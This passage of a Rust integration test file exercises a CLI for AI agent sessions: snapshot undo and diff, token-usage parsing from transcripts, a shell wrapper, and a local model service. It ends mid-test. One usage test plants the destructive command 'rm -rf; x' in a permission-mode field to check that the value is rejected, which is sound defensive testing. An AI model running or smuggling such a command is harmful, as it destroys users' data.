fn agent_undo_refused_while_another_session_runs_in_the_same_checkout_one_in_its_own_worktree_is_no_bar() {
    let mut t = Ctx::setup();
    if !t.undo_env() {
        return;
    }
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    t.rm(&[t.live("work")]);
    t.agent_works();
    mkdir(t.f("sub"));
    let sub = t.p("PROJ").join("sub");
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "other", "--dir", sub.to_str().unwrap()]));
    write(t.live("mine"), ""); // one started by hand, with no record
    write(t.live("other~app1"), ""); // the Agents app's view of one
    let o = t.pulsar(&["agent", "undo", "work", "--yes"]);
    assert_ne!(o.status, 0);
    assert!(o.output.ends_with("other is running in this checkout (~/code/proj), and its agent could write here mid-undo; end it first (pulsar agent sessions --kill other)"), "{}", o.output);
    assert_eq!(
        (o.status, o.output.as_str()),
        (1, "pulsar: other is running in this checkout (~/code/proj), and its agent could write here mid-undo; end it first (pulsar agent sessions --kill other)")
    );
    assert!(t.f("added.txt").is_file());
    assert!(t.git(&["for-each-ref", "refs/pulsar/undone/"]).output.is_empty());
    t.ok(t.pulsar(&["agent", "sessions", "--kill", "other"]));
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "wt", "--worktree"]));
    assert!(exists(t.live("wt")));
    let o = t.pulsar(&["agent", "undo", "work", "--yes"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(!exists(t.f("added.txt")));
}

#[test]
fn agent_undo_an_untracked_file_over_the_size_limit_is_left_out_and_named() {
    let mut t = Ctx::setup();
    if !t.undo_env() {
        return;
    }
    t.set("PULSAR_UNDO_MAX_BYTES", "10");
    std::fs::write(t.f("big.bin"), vec![0u8; 100]).unwrap();
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    let snap = t.ok(t.git(&["for-each-ref", "--format=%(refname)", "refs/pulsar/undo/work/"])).output;
    assert_ne!(t.git(&["cat-file", "-e", &format!("{snap}:big.bin")]).status, 0);
    assert!(has_line(&t.ok(t.git(&["log", "-1", "--format=%B", &snap])).output, "big.bin"));
    t.ok(t.git(&["cat-file", "-e", &format!("{snap}:untracked.txt")]));
    // the copy an undo takes first leaves one out the same way, and the undo leaves the file
    t.rm(&[t.live("work")]);
    std::fs::write(t.f("late.bin"), vec![0u8; 100]).unwrap();
    t.append("edited.txt", "agent\n");
    let o = t.pulsar(&["agent", "undo", "work", "--yes"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let undone = t.ok(t.git(&["for-each-ref", "--format=%(refname)", "refs/pulsar/undone/work/"])).output;
    let msg = t.ok(t.git(&["log", "-1", "--format=%B", &undone])).output;
    assert!(msg.ends_with("\n\nNot in it (untracked, over 0 MB):\nbig.bin\nlate.bin"), "{msg}");
    assert_ne!(t.git(&["cat-file", "-e", &format!("{undone}:late.bin")]).status, 0, "late.bin is in the snapshot");
    assert_eq!(t.git(&["cat-file", "-t", &format!("{undone}:untracked.txt")]).output, "blob");
    assert!(t.f("late.bin").is_file() && t.f("big.bin").is_file());
    assert_eq!(t.text_of("edited.txt"), "two");
}

#[test]
fn agent_undo_nothing_to_go_back_to_outside_git_forget_drops_a_sessions_snapshots() {
    let mut t = Ctx::setup();
    if !t.undo_env() {
        return;
    }
    let plain = t.p("HOME").join("plain");
    mkdir(&plain);
    t.cd(&plain);
    let o = t.pulsar(&["agent", "run", "claude", "--tmux", "plain"]);
    assert!(o.output.contains("is not in a git repository, so pulsar agent undo has nothing to go back to"), "{}", o.output);
    let o = t.pulsar(&["agent", "undo", "plain"]);
    assert_ne!(o.status, 0);
    assert!(o.output.contains("is not in a git repository"), "{}", o.output);
    let ps = plain.display().to_string();
    assert_eq!((o.status, o.output.clone()), (1, format!("pulsar: {ps} is not in a git repository; there is nothing to undo to")));
    let o = t.pulsar(&["agent", "diff", "plain"]);
    assert_eq!((o.status, o.output.clone()), (1, format!("pulsar: {ps} is not in a git repository; there is nothing to compare with")));
    // a record that names a folder since gone
    let nowhere = t.p("HOME").join("nowhere");
    mkdir(&nowhere);
    t.cd(&nowhere);
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "gone"]));
    t.rm(&[t.live("gone")]);
    t.cd(t.p("PROJ"));
    std::fs::remove_dir(&nowhere).unwrap();
    let o = t.pulsar(&["agent", "undo", "gone"]);
    assert_eq!((o.status, o.output.clone()), (1, format!("pulsar: gone ran in {}, which is gone", nowhere.display())));
    // a session that has no snapshot yet
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "fresh"]));
    t.rm(&[t.live("fresh")]);
    for r in t.ok(t.git(&["for-each-ref", "--format=%(refname)", "refs/pulsar/undo/fresh/"])).output.lines() {
        t.ok(t.git(&["update-ref", "-d", r]));
    }
    for c in ["undo", "diff"] {
        let o = t.pulsar(&["agent", c, "fresh"]);
        assert_eq!((o.status, o.output.as_str()), (1, "pulsar: no snapshot of fresh yet: one is taken each time the session starts"), "{c}");
    }
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    t.rm(&[t.live("work")]);
    t.agent_works();
    t.ok(t.pulsar(&["agent", "undo", "work", "--yes"]));
    assert!(!t.git(&["for-each-ref", "refs/pulsar/"]).output.is_empty());
    t.ok(t.pulsar(&["agent", "sessions", "--forget", "work"]));
    assert!(t.git(&["for-each-ref", "refs/pulsar/"]).output.is_empty());
}

// The cases below came from rust/pulsar-cli/tests/undo.rs, where they ran a
// stand-in git: here the repository is a real one, in the case's folder.

#[test]
fn agent_undo_and_diff_usage_and_the_words_they_refuse() {
    let mut t = Ctx::setup();
    if !t.undo_env() {
        return;
    }
    let o = t.pulsar(&["agent", "undo", "--help"]);
    assert_eq!(
        (o.status, o.output.as_str()),
        (0, "usage: pulsar agent undo <session> [--list | --to <n> | --redo | --file <path> [--uncommitted | --last-turn]] [--yes | --dry-run]")
    );
    let o = t.pulsar(&["agent", "diff", "-h"]);
    assert_eq!(o.output, "usage: pulsar agent diff <session> [--uncommitted | --last-turn] [--stat | --files --json] [-- <path>]");
    let usage = "pulsar: usage: pulsar agent undo <session> [--list | --to <n> | --redo] [--yes | --dry-run]";
    for (a, e) in [
        (vec![], usage),
        (vec!["a/b"], usage),
        (vec!["a", "b"], "pulsar: one session at a time"),
        (vec!["a", "--nope"], "pulsar: unknown option: --nope (pulsar agent undo <session> [--list | --to <n> | --redo] [--yes | --dry-run])"),
        (vec!["a", "--to"], "pulsar: --to wants a number from --list"),
        (vec!["a", "--file"], "pulsar: --file wants a path in the project"),
        (vec!["a", "--uncommitted", "--last-turn"], "pulsar: --uncommitted or --last-turn, not both"),
        (vec!["nope"], "pulsar: no session called nope (pulsar agent sessions)"),
    ] {
        let mut args = vec!["agent", "undo"];
        args.extend(a.iter());
        let o = t.pulsar(&args);
        assert_eq!((o.status, o.output.as_str()), (1, e), "{a:?}");
    }
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    let o = t.pulsar(&["agent", "undo", "work", "--file", "x", "--list"]);
    assert_eq!(o.output, "pulsar: --file goes alone (with --uncommitted or --last-turn, --yes or --dry-run)");
    let o = t.pulsar(&["agent", "undo", "work", "--file", "/x"]);
    assert_eq!(o.output, "pulsar: --file wants a path inside the project, as agent diff names it");
    let o = t.pulsar(&["agent", "diff", "work", "--", "a", "b"]);
    assert_eq!(o.output, "pulsar: one path after --");
    let o = t.pulsar(&["agent", "diff", "work", "--bogus"]);
    assert_eq!(
        o.output,
        "pulsar: unknown option: --bogus (usage: pulsar agent diff <session> [--uncommitted | --last-turn] [--stat | --files --json] [-- <path>])"
    );
    let o = t.pulsar(&["agent", "diff", "w/x"]);
    assert_eq!(o.output, "pulsar: usage: pulsar agent diff <session> [--uncommitted | --last-turn] [--stat | --files --json] [-- <path>]");
    // --json is read anywhere on the line
    let o = t.pulsar(&["--json", "agent", "undo", "work", "--list"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(t.jq("length", &o.output), "1", "{}", o.output);
    // nothing to do
    t.rm(&[t.live("work")]);
    let o = t.pulsar(&["agent", "undo", "work", "--dry-run"]);
    assert!(o.output.starts_with("nothing to do: the files are as they were "), "{}", o.output);
}

#[test]
fn agent_undo_a_size_limit_padded_with_any_space_tests_skip_is_still_a_number() {
    for v in ["52428800\r", "\x0b52428800", "52428800\x0c"] {
        let mut t = Ctx::setup();
        if !t.undo_env() {
            return;
        }
        t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
        t.rm(&[t.live("work")]);
        t.append("edited.txt", "agent\n");
        let o = t.pulsar_with("PULSAR_UNDO_MAX_BYTES", v, &["agent", "undo", "work", "--yes"]);
        assert_eq!(o.status, 0, "{v:?}: {}", o.output);
        assert!(!o.output.contains("pulsar: "), "{v:?}: {}", o.output);
        assert_eq!(t.text_of("edited.txt"), "two", "{v:?}");
        // the untracked file is in the copy taken before the undo
        let undone = t.ok(t.git(&["for-each-ref", "--format=%(refname)", "refs/pulsar/undone/work/"])).output;
        assert_eq!(t.git(&["cat-file", "-t", &format!("{undone}:untracked.txt")]).output, "blob", "{v:?}");
    }
}

#[test]
fn agent_diff_a_path_that_isnt_utf_8_reaches_git_as_its_bytes() {
    use std::os::unix::ffi::OsStrExt;
    let mut t = Ctx::setup();
    if !t.undo_env() {
        return;
    }
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    let name = std::ffi::OsStr::from_bytes(b"bad\xff");
    std::fs::write(t.p("PROJ").join(name), "bytes\n").unwrap();
    let mut c = t.cmd(&t.pulsar, &["agent", "diff", "work", "--"]);
    c.arg(name);
    let o = t.run_cmd(c);
    assert_eq!(o.status, 0, "{}", o.output);
    // git names the file it was asked for, the byte as it is (\377): a
    // name made text on the way (U+FFFD for the byte) is no file's, and shows nothing
    assert!(o.output.contains(r#"diff --git "a/bad\377" "b/bad\377""#) && o.output.contains("+bytes"), "{}", o.output);
}

#[test]
fn agent_undo_a_size_limit_that_is_no_number_stops_the_undo_before_anything_changes() {
    let lay = || {
        let mut t = Ctx::setup();
        if !t.undo_env() {
            return None;
        }
        t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
        t.rm(&[t.live("work")]);
        t.agent_works();
        write(t.f("big.bin"), &"x".repeat(100));
        Some(t)
    };
    for odd in ["abc", "0x10", "99999999999999999999"] {
        let Some(t) = lay() else { return };
        let o = t.pulsar_with("PULSAR_UNDO_MAX_BYTES", odd, &["agent", "undo", "work", "--yes"]);
        assert_eq!(o.status, 1, "{}", o.output);
        assert!(
            o.output.ends_with(&format!("pulsar: {odd}: not a number\npulsar: git could not read the files as they are now")),
            "{}",
            o.output
        );
        assert!(t.git(&["for-each-ref", "refs/pulsar/undone/"]).output.is_empty());
        assert!(t.f("added.txt").is_file() && t.f("big.bin").is_file());
        assert_eq!(t.text_of("edited.txt"), "two\nagent");
    }
    // a leading zero changes nothing: 08 is eight bytes
    let Some(t) = lay() else { return };
    let o = t.pulsar_with("PULSAR_UNDO_MAX_BYTES", "08", &["agent", "undo", "work", "--yes"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let undone = t.ok(t.git(&["for-each-ref", "--format=%(refname)", "refs/pulsar/undone/work/"])).output;
    let msg = t.ok(t.git(&["log", "-1", "--format=%B", &undone])).output;
    assert!(msg.contains("\n\nNot in it (untracked, over 0 MB):\nbig.bin"), "{msg}");
}

#[test]
fn agent_undo_a_file_it_cannot_delete_is_named_and_the_undo_says_it_did_not_finish() {
    use std::os::unix::fs::PermissionsExt;
    // the file and why, and that failure is the undo's: the state before it
    // is named, never "done"
    let mut t = Ctx::setup();
    if !t.undo_env() {
        return;
    }
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    t.agent_works();
    t.rm(&[t.live("work")]);
    let locked = t.f("deep/er");
    std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o555)).unwrap();
    let o = t.pulsar(&["agent", "undo", "work", "--yes"]);
    std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o755)).unwrap();
    assert_eq!(o.status, 1, "{}", o.output);
    assert!(
        o.output.contains("could not delete deep/er/new.txt: Permission denied (os error 13)\npulsar: git could not restore every file; the state before this is "),
        "{}",
        o.output
    );
    assert!(!o.output.contains("done."), "{}", o.output);
    assert!(t.f("deep/er/new.txt").is_file());
    // the rest was done: the agent's other new file is gone
    assert!(!exists(t.f("added.txt")));
}

// agent usage: tokens from Claude's own transcript, each message once

const USAGE_JSON: &str = r#"{"model":"claude-opus-5-5","requests":2,"subagent_requests":1,"context":272502,"read":3273512,"read_cached":272000,"written":2100}"#;

#[test]
fn agent_usage_each_message_counted_once_subagents_included_context_from_the_latest_main_message() {
    let mut t = Ctx::setup();
    if !t.usage_env() {
        return;
    }
    let o = t.pulsar(&["agent", "usage", "work", "--json"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(t.jqc(".", &o.output), USAGE_JSON, "{}", o.output);
    let o = t.pulsar(&["agent", "usage", "work"]);
    assert!(o.output.contains("context now  273k tokens"), "{}", o.output);
    assert!(o.output.contains("requests     2, and 1 by subagents"), "{}", o.output);
    assert!(o.output.contains("read         3.3M tokens (272k of them from the cache)"), "{}", o.output);
    assert!(o.output.contains("written      2k tokens"), "{}", o.output);
}

#[test]
fn agent_usage_claudes_permission_mode_as_it_last_wrote_it_down_none_when_it_wrote_none_or_nonsense() {
    let mut t = Ctx::setup();
    if !t.usage_env() {
        return;
    }
    let f = t.transcript();
    let o = t.pulsar(&["agent", "usage", "work", "--json"]);
    assert_eq!(t.jq(r#"has("mode")"#, &o.output), "false", "{}", o.output);
    let mut text = read(&f);
    text.push_str("{\"type\":\"permission-mode\",\"permissionMode\":\"auto\"}\n{\"type\":\"mode\",\"mode\":\"normal\"}\n{\"type\":\"permission-mode\",\"permissionMode\":\"plan\"}\n");
    write(&f, &text);
    let o = t.pulsar(&["agent", "usage", "work", "--json"]);
    assert_eq!(t.jq(".mode", &o.output), "plan", "{}", o.output);
    let o = t.pulsar(&["agent", "sessions", "--json"]);
    assert_eq!(t.jq(r#".[] | select(.name == "work") | .usage.mode"#, &o.output), "plan", "{}", o.output);
    text.push_str("{\"type\":\"permission-mode\",\"permissionMode\":\"rm -rf; x\"}\n");
    write(&f, &text);
    let o = t.pulsar(&["agent", "usage", "work", "--json"]);
    assert_eq!(t.jq(r#"has("mode")"#, &o.output), "false", "{}", o.output);
}

#[test]
fn agent_usage_claude_carried_on_in_another_transcript_resumed_from_inside_it_the_session_follows_it_its_meter_and_its_continue_too() {
    let mut t = Ctx::setup();
    if !t.usage_env() {
        return;
    }
    let d = t.p("TRANSCRIPTS");
    let id = t.p("ID").display().to_string();
    let (new, other) = ("99999999-8888-7777-6666-555555555555", "11111111-0000-0000-0000-000000000000");
    // a newer transcript in the folder that came from elsewhere: not this session's
    write(
        d.join(format!("{other}.jsonl")),
        &format!(
            "{{\"type\":\"derived-from\",\"v\":1,\"sessionId\":\"{other}\",\"sessions\":[{{\"type\":\"claude_code_session\",\"id\":\"{other}\",\"via\":\"resume\"}}]}}\n{{\"type\":\"assistant\",\"timestamp\":\"2026-11-05T11:00:00Z\",\"message\":{{\"id\":\"o1\",\"model\":\"claude-opus-5-5\",\"usage\":{{\"input_tokens\":1,\"cache_creation_input_tokens\":0,\"cache_read_input_tokens\":0,\"output_tokens\":1}}}}}}\n"
        ),
    );
    t.touch_d("+1 minute", &d.join(format!("{other}.jsonl")));
    // an older one that came from this id (a fork from before): not where it went on
    let old = "22222222-0000-0000-0000-000000000000";
    write(
        d.join(format!("{old}.jsonl")),
        &format!("{{\"type\":\"derived-from\",\"v\":1,\"sessionId\":\"{old}\",\"sessions\":[{{\"type\":\"claude_code_session\",\"id\":\"{id}\",\"via\":\"resume\"}}]}}\n"),
    );
    t.touch_d("-1 day", &d.join(format!("{old}.jsonl")));
    let o = t.pulsar(&["agent", "usage", "work", "--json"]);
    assert_eq!(t.jq(".context", &o.output), "272502", "followed a stranger: {}", o.output);
    assert_eq!(t.rec_id("work"), id, "id moved");
    let rec = t.p("REC").join("work.session");
    assert!(read(&rec).lines().any(|l| l.starts_with("follow_seen=")), "the look wasn't noted");
    // the one this session went on in: it says it came from this id
    write(
        d.join(format!("{new}.jsonl")),
        &format!(
            "{{\"type\":\"user\",\"message\":{{\"content\":\"x\"}}}}\n{{\"type\":\"derived-from\",\"v\":1,\"sessionId\":\"{new}\",\"sessions\":[{{\"type\":\"claude_code_session\",\"id\":\"{new}\",\"via\":\"resume\"}},{{\"type\":\"claude_code_session\",\"id\":\"{id}\",\"via\":\"resume\"}}]}}\n{{\"type\":\"assistant\",\"timestamp\":\"2026-11-05T12:00:00Z\",\"message\":{{\"id\":\"n1\",\"model\":\"claude-opus-5-5\",\"usage\":{{\"input_tokens\":5,\"cache_creation_input_tokens\":0,\"cache_read_input_tokens\":40000,\"output_tokens\":9}}}}}}\n"
        ),
    );
    t.touch_d("+2 minutes", &d.join(format!("{new}.jsonl")));
    // the old one unchanged since the last look: not looked at again
    t.pulsar(&["agent", "usage", "work", "--json"]);
    assert_eq!(t.rec_id("work"), id, "looked again at an unchanged transcript");
    // once it changes, the look finds where it went on
    let mut text = read(t.transcript());
    text.push_str("{\"type\":\"summary\",\"summary\":\"y\"}\n");
    write(d.join(format!("{id}.jsonl")), &text);
    let o = t.pulsar(&["agent", "usage", "work", "--json"]);
    assert_eq!(t.jq(".context", &o.output), "40005", "{}", o.output);
    assert_eq!(t.rec_id("work"), new);
    let o = t.pulsar(&["agent", "sessions", "--json"]);
    assert_eq!(t.jq(r#".[] | select(.name == "work") | .conversation"#, &o.output), new, "{}", o.output);
    // its hooks still write under the id they were started with: a Stop there is still its Stop
    assert!(has_line(&read(&rec), &format!("hook_id={id}")), "{}", read(&rec));
    let alerts = t.p("HOME").join(".local/state/pulsar/agent-alerts");
    write(alerts.join(format!("{id}.json")), r#"{"hook_event_name":"Stop"}"#);
    t.pulsar(&["agent", "notify", "work"]);
    let opt = read(t.p("TMUX_LIVE").join(".work.opt"));
    assert_eq!(opt.lines().nth(1), Some("Stop"), "the hooks' Stop was lost: {opt}");
}

#[test]
fn agent_usage_counted_once_and_kept_while_the_transcript_doesnt_change_counted_again_when_it_does() {
    let mut t = Ctx::setup();
    if !t.usage_env() {
        return;
    }
    use std::os::unix::fs::PermissionsExt;
    let f = t.transcript();
    let o = t.pulsar(&["agent", "usage", "work", "--json"]);
    assert_eq!(t.jq(".requests", &o.output), "2", "{}", o.output);
    // unchanged: the kept count, without reading it (it can't be read now)
    std::fs::set_permissions(&f, std::fs::Permissions::from_mode(0o000)).unwrap();
    let o = t.pulsar(&["agent", "usage", "work", "--json"]);
    std::fs::set_permissions(&f, std::fs::Permissions::from_mode(0o644)).unwrap();
    assert_eq!(t.jq(".requests", &o.output), "2", "not kept: {}", o.output);
    // changed: counted again
    let mut text = read(&f);
    text.push_str("{\"type\":\"assistant\",\"timestamp\":\"2026-11-05T10:09:00Z\",\"message\":{\"id\":\"m3\",\"model\":\"claude-opus-5-5\",\"usage\":{\"input_tokens\":1,\"cache_creation_input_tokens\":0,\"cache_read_input_tokens\":5,\"output_tokens\":2}}}\n");
    write(&f, &text);
    let o = t.pulsar(&["agent", "usage", "work", "--json"]);
    assert_eq!(t.jq(r#"[.requests, .context] | join(" ")"#, &o.output), "3 6", "{}", o.output);
}

#[test]
fn agent_usage_an_api_errors_stand_in_message_is_no_request_no_model_and_no_context() {
    let mut t = Ctx::setup();
    if !t.usage_env() {
        return;
    }
    // how Claude Code writes an API error: an assistant message of its own
    let mut text = read(t.transcript());
    text.push_str("{\"type\":\"assistant\",\"timestamp\":\"2026-11-05T10:05:00Z\",\"isApiErrorMessage\":true,\"message\":{\"id\":\"e1\",\"model\":\"<synthetic>\",\"usage\":{\"input_tokens\":0,\"cache_creation_input_tokens\":0,\"cache_read_input_tokens\":0,\"output_tokens\":0}}}\n");
    write(t.transcript(), &text);
    let o = t.pulsar(&["agent", "usage", "work", "--json"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(t.jqc(".", &o.output), USAGE_JSON, "{}", o.output);
    let o = t.pulsar(&["agent", "sessions"]);
    let re = regex::Regex::new(r"work +claude +running +0m +273k +~/code/proj").unwrap();
    assert!(re.is_match(&o.output), "{}", o.output);
}

#[test]
fn agent_usage_a_sandboxed_conversation_is_read_from_the_sandboxs_home_other_agents_and_empty_ones_say_why() {
    let mut t = Ctx::setup();
    if !t.usage_env() {
        return;
    }
    let home = t.p("HOME");
    let sb = home.join(".local/share/pulsar/sandbox/claude");
    mkdir(&sb);
    t.ok(t.run(t.tool("cp"), &["-a", home.join(".claude").to_str().unwrap(), &format!("{}/", sb.display())]));
    let rec = t.p("REC").join("work.session");
    let text: String =
        read(&rec).lines().map(|l| if l.starts_with("sandbox=") { "sandbox=on".to_string() } else { l.to_string() } + "\n").collect();
    write(&rec, &text);
    // the host's copy is older and says something else: the sandbox's counts
    let host = t.transcript();
    write(&host, "{\"type\":\"assistant\",\"timestamp\":\"2026-11-04T00:00:00Z\",\"message\":{\"id\":\"old\",\"usage\":{\"output_tokens\":7}}}\n");
    t.touch_d("-1 hour", &host);
    let o = t.pulsar(&["agent", "usage", "work", "--json"]);
    assert_eq!(t.jq(".written", &o.output), "2100", "{}", o.output);
    write_exec(t.stub.join("codex"), "#!/bin/sh\nexit 0\n");
    t.ok(t.pulsar(&["agent", "run", "codex", "--tmux", "cx"]));
    let o = t.pulsar(&["agent", "usage", "cx"]);
    assert_ne!(o.status, 0);
    assert!(o.output.contains("usage is read from Claude Code's transcripts only"), "{}", o.output);
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "fresh"]));
    let o = t.pulsar(&["agent", "usage", "fresh"]);
    assert_ne!(o.status, 0);
    assert!(o.output.contains("no conversation on disk yet"), "{}", o.output);
}

#[test]
fn agent_sessions_a_waiting_session_says_so_with_its_context_json_carries_it_all() {
    let mut t = Ctx::setup();
    if !t.usage_env() {
        return;
    }
    write(t.p("PROJ").join("f"), "x\n");
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "other"]));
    write(t.p("TMUX_LIVE").join(".work.opt"), "@pulsar-alert\nStop\n");
    let o = t.pulsar(&["agent", "sessions"]);
    assert!(regex::Regex::new(r"work +claude +waiting +0m +273k +~/code/proj").unwrap().is_match(&o.output), "{}", o.output);
    assert!(regex::Regex::new(r"other +claude +running +0m +- +").unwrap().is_match(&o.output), "{}", o.output);
    let o = t.pulsar(&["agent", "sessions", "--json"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let w = t.jqc(r#".[] | select(.name == "work")"#, &o.output);
    assert_eq!(t.jq(".state", &w), "waiting");
    assert_eq!(t.jq(".waiting_for", &w), "Stop");
    assert_eq!(t.jq(".dir", &w), t.p("PROJ").display().to_string());
    assert_eq!(t.jq(".conversation", &w), t.p("ID").display().to_string());
    assert_eq!(t.jq(".snapshots", &w), "1");
    assert_eq!(t.jq(".usage.context", &w), "272502");
    assert_eq!(t.jq(".started | type", &w), "number");
    assert_eq!(t.jq(r#".[] | select(.name == "other") | .usage"#, &o.output), "null");
    t.rm(&[t.live("work")]);
    let o = t.pulsar(&["agent", "sessions", "--json"]);
    assert_eq!(t.jq(r#".[] | select(.name == "work") | [.state, .started] | @tsv"#, &o.output), "ended\t");
}

// /etc/profile.d/pulsar-agents.sh: typing an agent's name goes through
// `pulsar agent run`, in interactive bash only, unless wrap is off.

#[test]
fn typing_an_agents_name_in_interactive_bash_goes_through_pulsar_agent_run_arguments_intact() {
    let mut t = Ctx::setup();
    let snippet = t.dir.join("../system_files/etc/profile.d/pulsar-agents.sh");
    let cli = t.tmp.join("cli");
    write_exec(&cli, "#!/bin/sh\nfor a in \"$@\"; do printf \"[%s]\" \"$a\"; done; echo\n");
    let home = t.tmp.join("home");
    mkdir(&home);
    t.setp("HOME", &home);
    t.setp("XDG_CONFIG_HOME", &home.join(".config"));
    let mut c = t.cmd(
        t.tool("bash"),
        &["--norc", "-i", "-c", &format!(". '{}'; claude --resume 'two words'; codex x", snippet.display())],
    );
    c.env("PULSAR_CLI_PATH", &cli);
    let o = t.run_stdout(c);
    assert!(o.output.contains("[agent][run][claude][--][--resume][two words]"), "{}", o.output);
    assert!(o.output.contains("[agent][run][codex][--][x]"), "{}", o.output);
}

#[test]
fn the_wrapper_stays_out_of_scripts_of_a_sandbox_and_of_a_shell_that_turned_it_off() {
    let mut t = Ctx::setup();
    let snippet = t.dir.join("../system_files/etc/profile.d/pulsar-agents.sh");
    let cli = t.tmp.join("cli");
    write_exec(&cli, "#!/bin/sh\necho wrapped\n");
    let home = t.tmp.join("home");
    let xdg = home.join(".config");
    mkdir(&home);
    t.setp("HOME", &home);
    t.setp("XDG_CONFIG_HOME", &xdg);
    let probe = format!(". '{}'; type -t claude", snippet.display());
    // "file" when an install is on PATH, nothing when not: never "function"
    let mut c = t.cmd(t.tool("bash"), &["-c", &probe]);
    c.env("PULSAR_CLI_PATH", &cli);
    let o = t.run_cmd(c);
    assert!(!o.output.contains("function"), "{}", o.output);
    let mut c = t.cmd(t.tool("bash"), &["--norc", "-i", "-c", &probe]);
    c.env("PULSAR_CLI_PATH", &cli).env("PULSAR_SANDBOX", "1");
    let o = t.run_stdout(c);
    assert!(!o.output.contains("function"), "{}", o.output);
    let conf = xdg.join("pulsar/agent.conf");
    if t.is_root() {
        // agent sandbox refuses root; the shell only reads the file
        write(&conf, "wrap = off\n");
    } else {
        t.ok(t.pulsar_with("PULSAR_AGENT_CONF", conf.to_str().unwrap(), &["agent", "sandbox", "wrap", "off"]));
    }
    assert!(has_line(&read(&conf), "wrap = off"));
    let mut c = t.cmd(t.tool("bash"), &["--norc", "-i", "-c", &probe]);
    c.env("PULSAR_CLI_PATH", &cli);
    let o = t.run_stdout(c);
    assert!(!o.output.contains("function"), "{}", o.output);
}

// agent model: the quadlet it writes, the key, and the opencode provider.
// systemctl is stubbed; nothing is pulled or run.

#[test]
fn agent_model_on_cuda_on_the_nvidia_image_a_key_127_0_0_1_only_and_no_autostart() {
    let mut t = Ctx::setup();
    if !t.model_env() {
        return;
    }
    let unit = t.p("UNIT");
    t.manifest_variant("nvidia");
    let o = t.pulsar(&["agent", "model", "on", "--model", "owner/Some-GGUF:Q4_K_M"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let u = read(&unit);
    assert!(has_line(&u, "Image=ghcr.io/ggml-org/llama.cpp:server-cuda"));
    assert!(has_line(&u, "AddDevice=nvidia.com/gpu=all"));
    assert!(has_line(&u, "PublishPort=127.0.0.1:8080:8080"));
    assert!(u.contains("-hf owner/Some-GGUF:Q4_K_M --jinja"));
    assert!(u.contains("--api-key-file /run/model-key --cors-origins http://127.0.0.1:8080"));
    assert!(!u.lines().any(|l| l.starts_with("[Install]")));
    use std::os::unix::fs::PermissionsExt;
    let key = t.p("HOME").join(".config/pulsar/model-key");
    assert_eq!(std::fs::metadata(&key).unwrap().permissions().mode() & 0o7777, 0o600);
    assert_eq!(std::fs::metadata(&key).unwrap().len(), 64);
    assert!(has_line(&read(t.p("SYSTEMCTL_LOG")), "--user restart pulsar-model.service"));
    t.pulsar(&["agent", "model", "on", "--model", "owner/Some-GGUF", "--at-login"]);
    assert!(has_line(&read(&unit), "WantedBy=default.target"));
}

#[test]
fn agent_model_on_vulkan_where_there_is_a_gpu_but_no_nvidia_image_cpu_where_there_is_none() {
    let mut t = Ctx::setup();
    if !t.model_env() {
        return;
    }
    let unit = t.p("UNIT");
    t.manifest_variant("vanilla");
    let dri = t.tmp.join("dri");
    mkdir(&dri);
    t.ok(t.pulsar_with("PULSAR_DRI", dri.to_str().unwrap(), &["agent", "model", "on"]));
    let u = read(&unit);
    assert!(has_line(&u, "Image=ghcr.io/ggml-org/llama.cpp:server-vulkan"));
    assert!(has_line(&u, "AddDevice=/dev/dri"));
    t.ok(t.pulsar_with("PULSAR_DRI", t.tmp.join("none").to_str().unwrap(), &["agent", "model", "on"]));
    let u = read(&unit);
    assert!(has_line(&u, "Image=ghcr.io/ggml-org/llama.cpp:server"));
    assert!(!u.contains("AddDevice"));
}

#[test]
fn agent_model_adds_opencodes_provider_beside_its_others_with_the_key_and_off_takes_it_back() {
    let mut t = Ctx::setup();
    if !t.model_env() {
        return;
    }
    let home = t.p("HOME");
    let f = home.join(".config/opencode/opencode.json");
    write(&f, "{\"model\":\"anthropic/claude\",\"provider\":{\"mine\":{\"name\":\"Mine\"}}}\n");
    t.ok(t.pulsar(&["agent", "model", "on", "--model", "owner/Coder-GGUF"]));
    let key = read(home.join(".config/pulsar/model-key"));
    t.ok(t.bash(
        r#"jq -e --arg k "$1" '.model == "anthropic/claude" and .provider.mine.name == "Mine"
        and .provider["pulsar-local"].options == {baseURL: "http://127.0.0.1:8080/v1", apiKey: $k}
        and .provider["pulsar-local"].models["Coder-GGUF"].tool_call == true' "$2""#,
        &[&key, f.to_str().unwrap()],
    ));
    // it holds the key: the user's alone
    use std::os::unix::fs::PermissionsExt;
    assert_eq!(std::fs::metadata(&f).unwrap().permissions().mode() & 0o7777, 0o600);
    let o = t.pulsar(&["agent", "model", "off"]);
    assert!(!exists(t.p("UNIT")));
    t.ok(t.bash(r#"jq -e '.provider["pulsar-local"] == null and .provider.mine.name == "Mine"' "$1""#, &[f.to_str().unwrap()]));
    assert!(o.output.contains("--purge deletes them"), "{}", o.output);
    t.ok(t.pulsar(&["agent", "model", "off", "--purge"]));
    assert!(!exists(t.p("PULSAR_MODEL_DIR")));
}

#[test]
fn agent_model_refuses_what_is_not_a_hugging_face_repo() {
    let mut t = Ctx::setup();
    if !t.model_env() {
        return;
    }
    let o = t.pulsar(&["agent", "model", "on", "--model", "justaname"]);
    assert_ne!(o.status, 0);
